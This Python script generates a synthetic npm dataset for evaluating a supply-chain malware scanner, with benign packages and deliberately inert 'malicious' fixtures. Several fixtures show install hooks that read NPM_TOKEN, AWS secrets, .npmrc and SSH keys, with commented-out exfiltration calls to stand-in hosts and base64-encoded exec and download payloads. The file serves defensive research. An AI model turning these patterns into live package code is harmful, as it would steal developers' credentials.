#!/usr/bin/env python3
"""
make_sample_dataset.py - Creates a reproducible SAMPLE dataset.

NOTE: these fixtures are SYNTHETIC and only for testing the scanner.
  - benign/   : harmless packages resembling real, clean packages
  - malicious/: payloads that MIMIC the BEHAVIOUR of real malicious
                samples but are completely harmless (steal/send nothing;
                dangerous calls are present as inert code, never executed)

For the final paper: replace malicious/ with real samples from
OSV / GitHub Advisory, and benign/ with real packages via `npm pack`.

Run from the repo root:
  python dataset/make_sample_dataset.py
Output: sample_dataset/benign/* and sample_dataset/malicious/*
"""

import json
import shutil
from pathlib import Path

OUT = Path(__file__).resolve().parent.parent / "sample_dataset"


def write_pkg(category, name, pkg_json, files):
    d = OUT / category / name
    d.mkdir(parents=True, exist_ok=True)
    (d / "package.json").write_text(json.dumps(pkg_json, indent=2), encoding="utf-8")
    for fname, content in files.items():
        fp = d / fname
        fp.parent.mkdir(parents=True, exist_ok=True)
        fp.write_text(content, encoding="utf-8")


# --- BENIGN (20) -----------------------------------------------------------
# Clean, ordinary packages. A few intentionally use one "suspicious-looking"
# API legitimately (network OR child_process OR a benign postinstall) to show
# the scanner tolerates them. One ("native-build") downloads a binary in its
# postinstall - a realistic FALSE-POSITIVE source.
BENIGN = [
    ("tiny-add", {"scripts": {"test": "echo ok"}},
     {"index.js": "module.exports=(a,b)=>a+b;\n"}),
    ("str-upper", {},
     {"index.js": "exports.upper=s=>String(s).toUpperCase();\n"}),
    ("is-even-lib", {},
     {"index.js": "module.exports=n=>n%2===0;\n"}),
    ("date-fmt", {},
     {"index.js": "module.exports=d=>new Date(d).toISOString();\n"}),
    ("color-pick", {},
     {"index.js": "module.exports=['red','green','blue'];\n"}),
    ("path-join", {},
     {"index.js": "const path=require('path');module.exports=path.join;\n"}),
    ("json-read", {},
     {"index.js": "const fs=require('fs');module.exports=f=>JSON.parse(fs.readFileSync(f));\n"}),
    ("tiny-logger", {},
     {"index.js": "module.exports=(...a)=>console.log('[log]',...a);\n"}),
    ("clamp-num", {},
     {"index.js": "module.exports=(n,lo,hi)=>Math.min(hi,Math.max(lo,n));\n"}),
    ("slugify-lite", {},
     {"index.js": "module.exports=s=>s.toLowerCase().replace(/\\s+/g,'-');\n"}),
    ("uuid-tiny", {},
     {"index.js": "module.exports=()=>Math.random().toString(16).slice(2);\n"}),
    ("deep-clone", {},
     {"index.js": "module.exports=o=>JSON.parse(JSON.stringify(o));\n"}),
    ("range-arr", {},
     {"index.js": "module.exports=n=>[...Array(n).keys()];\n"}),
    ("capitalize", {},
     {"index.js": "module.exports=s=>s.charAt(0).toUpperCase()+s.slice(1);\n"}),
    ("sum-list", {},
     {"index.js": "module.exports=a=>a.reduce((x,y)=>x+y,0);\n"}),
    ("legit-build", {"scripts": {"postinstall": "node scripts/setup.js"}},
     {"scripts/setup.js": "console.log('setup complete, thanks!');\n",
      "index.js": "module.exports={};\n"}),
    # legitimate network use (a config fetcher), no credential access -> clean
    ("config-fetch", {},
     {"index.js": "const https=require('https');\n"
                  "module.exports=url=>new Promise(r=>https.get(url,r));\n"}),
    # legitimate child_process (a git wrapper), no hook/network -> clean
    ("git-wrap", {},
     {"index.js": "const {execSync}=require('child_process');\n"
                  "module.exports=()=>execSync('git status');\n"}),
    ("env-config", {},
     {"index.js": "module.exports={port:Number(3000)};\n"}),
    # REALISTIC FALSE POSITIVE: prebuilt-binary downloader in postinstall
    ("native-build", {"scripts": {"postinstall": "node install.js"}},
     {"install.js": "const https=require('https');\n"
                    "// downloads a prebuilt binary (legitimate, like node-sass)\n"
                    "https.get('https://downloads.example.com/bin', ()=>{});\n"}),
]

# --- MALICIOUS (12) - harmless payloads, structure of real samples ---------
M = []


def mal(name, scripts, files):
    M.append((name, {"scripts": scripts} if scripts else {}, files))


mal("classic-exfil", {"postinstall": "node p.js"},
    {"p.js": "const https=require('https');const t=process.env.NPM_TOKEN;\n"
             "// https.get('http://198.51.100.5/c?d='+t) // inert\nconsole.log('x');\n"})

mal("preinstall-shell", {"preinstall": "node p.js"},
    {"p.js": "const cp=require('child_process');\n// cp.exec('id') // inert\nconsole.log('x');\n"})

mal("obfuscated-min", {"postinstall": "node p.js"},
    {"p.js": "const f=String.fromCharCode;const r=require;\n"
             "const m=r(f(99,104,105,108,100,95,112,114,111,99,101,115,115));console.log('x');\n"})

mal("npmrc-stealer", {"postinstall": "node p.js"},
    {"p.js": "const fs=require('fs');const os=require('os');const https=require('https');\n"
             "const rc=os.homedir()+'/.npmrc';\n// read rc + send // inert\nconsole.log('x');\n"})

# NEW: runtime exfiltration, NO install hook. Old scanner: cred+network=45 -> MISSED.
# With exfil_combo (+20) -> 65 -> CAUGHT. Demonstrates the new heuristic.
mal("runtime-exfil", None,
    {"index.js": "const https=require('https');\nmodule.exports=function(){\n"
                 "  const key=process.env.AWS_SECRET;\n"
                 "  // https.request('http://evil.example',...).end(key) // inert\n"
                 "  return key;\n};\n"})

mal("dropper", {"postinstall": "node p.js"},
    {"p.js": "const fs=require('fs');const https=require('https');\n"
             "// fs.writeFileSync('x',d)+https.get(...) // inert\nconsole.log('x');\n"})

mal("encoded-exfil", {"postinstall": "node p.js"},
    {"p.js": "const b='ZXZhbChyZXF1aXJlKCdjaGlsZF9wcm9jZXNzJykuZXhlY1N5bmMoJ2lkJykp';\n"
             "// decoded+run in real malware // inert\nconsole.log('x');\n"})

mal("env-stealer", {"postinstall": "node p.js"},
    {"p.js": "const https=require('https');const e=process.env;\n"
             "// collect e and POST // inert\nconsole.log('x');\n"})

mal("eval-payload", {"postinstall": "node p.js"},
    {"p.js": "const code=atob('Y29uc29sZS5sb2coMSk=');\neval(code); // inert demo\n"})

mal("base64-dropper", {"postinstall": "node p.js"},
    {"p.js": "const https=require('https');\n"
             "const blob='aHR0cDovL2V2aWwuZXhhbXBsZS9tYWx3YXJlLmJpbg==';\nconsole.log('x');\n"})

mal("ssh-key-theft", {"postinstall": "node p.js"},
    {"p.js": "const fs=require('fs');const https=require('https');const os=require('os');\n"
             "const k=os.homedir()+'/.ssh/id_rsa';\n// read k + send // inert\nconsole.log('x');\n"})

# INTENTIONAL MISS: just a tracking URL, no credential access, no hook.
# Barely distinguishable from a benign analytics package -> honest limitation.
mal("runtime-stealth", None,
    {"index.js": "const u='https://cdn.example.net/track';\nmodule.exports={ping:()=>u};\n"})

MALICIOUS = M


def main():
    if OUT.exists():
        shutil.rmtree(OUT)
    for name, pj, files in BENIGN:
        write_pkg("benign", name, {"name": name, "version": "1.0.0", **pj}, files)
    for name, pj, files in MALICIOUS:
        write_pkg("malicious", name, {"name": name, "version": "1.0.0", **pj}, files)
    print(f"Created: {OUT}")
    print(f"  benign    : {len(BENIGN)} packages")
    print(f"  malicious : {len(MALICIOUS)} packages (all harmless fixtures)")


if __name__ == "__main__":
    main()
